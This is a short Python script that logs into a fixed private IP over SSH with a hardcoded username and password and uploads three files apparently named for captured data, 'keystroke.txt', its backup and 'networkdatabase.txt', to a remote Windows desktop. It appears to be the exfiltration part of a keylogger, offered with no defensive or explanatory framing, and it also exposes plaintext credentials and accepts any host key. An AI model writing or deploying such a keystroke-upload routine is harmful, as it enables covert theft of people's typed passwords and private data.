import paramiko
from scp import SCPClient


REMOTE_HOST = "172.22.74.250"  
REMOTE_PORT = 22
USERNAME = "chirag"  
PASSWORD = "7737061489"  


LOCAL_FILE_1 = "keystroke.txt"  
LOCAL_FILE_2 = "keystroke_backup.txt"
LOCAL_FILE_3 = "networkdatabase.txt"
REMOTE_FILE_PATH = (r"C:\Users\user\Desktop")  

def ssh_connect_and_send_file():
    try:
        
        ssh_client = paramiko.SSHClient()
        ssh_client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        
        
        print(f"Connecting to {REMOTE_HOST}...")
        ssh_client.connect(
            hostname=REMOTE_HOST,
            port=REMOTE_PORT,
            username=USERNAME,
            password=PASSWORD  
            
        )
        print("Connected successfully.")
        
        
        with SCPClient(ssh_client.get_transport()) as scp:
            print(f"Sending file {LOCAL_FILE_1} and {LOCAL_FILE_2} and {LOCAL_FILE_3} to {REMOTE_FILE_PATH}...")
            scp.put(LOCAL_FILE_1 , REMOTE_FILE_PATH)
            scp.put(LOCAL_FILE_2 , REMOTE_FILE_PATH)
            scp.put(LOCAL_FILE_3, REMOTE_FILE_PATH)
            print("Files sent successfully.")
    
    except Exception as e:
        print(f"An error occurred: {e}")
    finally:
        ssh_client.close()
        print("Connection closed.")

if __name__ == "__main__":
    ssh_connect_and_send_file()
